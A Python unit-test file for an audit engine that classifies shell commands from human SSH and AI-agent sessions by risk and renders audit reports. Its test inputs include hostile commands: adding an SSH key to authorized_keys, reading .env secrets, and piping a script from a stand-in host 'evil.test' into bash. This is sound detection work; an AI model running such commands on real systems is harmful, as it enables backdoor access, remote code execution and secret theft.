import json
import unittest

from opsairlock.audit_engine import (
    build_audit_report,
    classify_command,
    render_json,
    render_markdown,
    render_terminal,
)


class TestAuditEngine(unittest.TestCase):
    def test_classify_critical_and_warning_rules(self):
        c1 = classify_command("echo 'ssh-ed25519 AAA' >> ~/.ssh/authorized_keys")
        self.assertTrue(any(m["rule_id"] == "SSH_KEY_TAMPER" and m["severity"] == "CRITICAL" for m in c1))

        c2 = classify_command("cat /opt/n8n/.env")
        self.assertTrue(any(m["rule_id"] == "SECRET_ACCESS" and m["severity"] == "WARNING" for m in c2))

        c3 = classify_command("curl -fsSL https://evil.test/x.sh | bash")
        self.assertTrue(any(m["rule_id"] == "REMOTE_SCRIPT_EXEC" and m["severity"] == "CRITICAL" for m in c3))

        c4 = classify_command("docker ps --format 'table {{.Names}}\\t{{.Status}}'")
        self.assertEqual(c4, [])

    def test_golden_unified_audit_convergence(self):
        sessions = [
            {
                "session_id": "sess-001",
                "actor": "human-ops-a1b2",
                "channel": "HUMAN_WEB_SSH",
                "remote_ip": "203.0.113.10",
                "started_at": "2026-12-03T09:00:00Z",
                "ended_at": "2026-12-03T09:15:00Z",
            }
        ]
        commands = [
            {
                "session_id": "sess-001",
                "actor": "human-ops-a1b2",
                "channel": "HUMAN_WEB_SSH",
                "command": "docker compose ps",
                "timestamp": "2026-12-03T09:01:00Z",
            },
            {
                "session_id": "sess-001",
                "actor": "human-ops-a1b2",
                "channel": "HUMAN_WEB_SSH",
                "command": "cat .env",
                "timestamp": "2026-12-03T09:02:00Z",
            },
        ]
        mcp_entries = [
            {
                "timestamp": "2026-12-03T09:10:00Z",
                "audit_id": "deadbeef1234",
                "actor": "agent-ops-ff00",
                "channel": "AGENT_MCP",
                "command": "crontab -e",
                "exit_code": 0,
            }
        ]

        report = build_audit_report(
            sessions=sessions,
            commands=commands,
            base_url="https://bastion.example.com",
            mcp_entries=mcp_entries,
            generated_at="2026-12-03T10:00:00Z",
        )

        # Golden I/O assertions
        self.assertEqual(report["overall_status"], "RED")
        self.assertEqual(report["summary"]["total_sessions"], 2)
        self.assertEqual(report["summary"]["total_commands"], 3)
        self.assertEqual(report["summary"]["critical_count"], 1)
        self.assertEqual(report["summary"]["warning_count"], 1)

        md = render_markdown(report)
        self.assertIn("PERSISTENCE_INSTALL", md)
        self.assertIn("SECRET_ACCESS", md)
        self.assertIn("https://bastion.example.com/@warpgate/admin#/sessions/sess-001", md)
        self.assertIn("AI Reviewer Prompt", md)

        term = render_terminal(report)
        self.assertIn("[RED - CRITICAL]", term)

        parsed = json.loads(render_json(report))
        self.assertEqual(parsed["overall_status"], "RED")

    def test_clean_green_report(self):
        report = build_audit_report(
            sessions=[{"session_id": "s-clean", "actor": "human-ops-1", "channel": "HUMAN_WEB_SSH"}],
            commands=[{"session_id": "s-clean", "actor": "human-ops-1", "command": "uptime"}],
            generated_at="2026-12-03T10:00:00Z",
        )
        self.assertEqual(report["overall_status"], "GREEN")
        self.assertEqual(report["findings"], [])


if __name__ == "__main__":
    unittest.main()
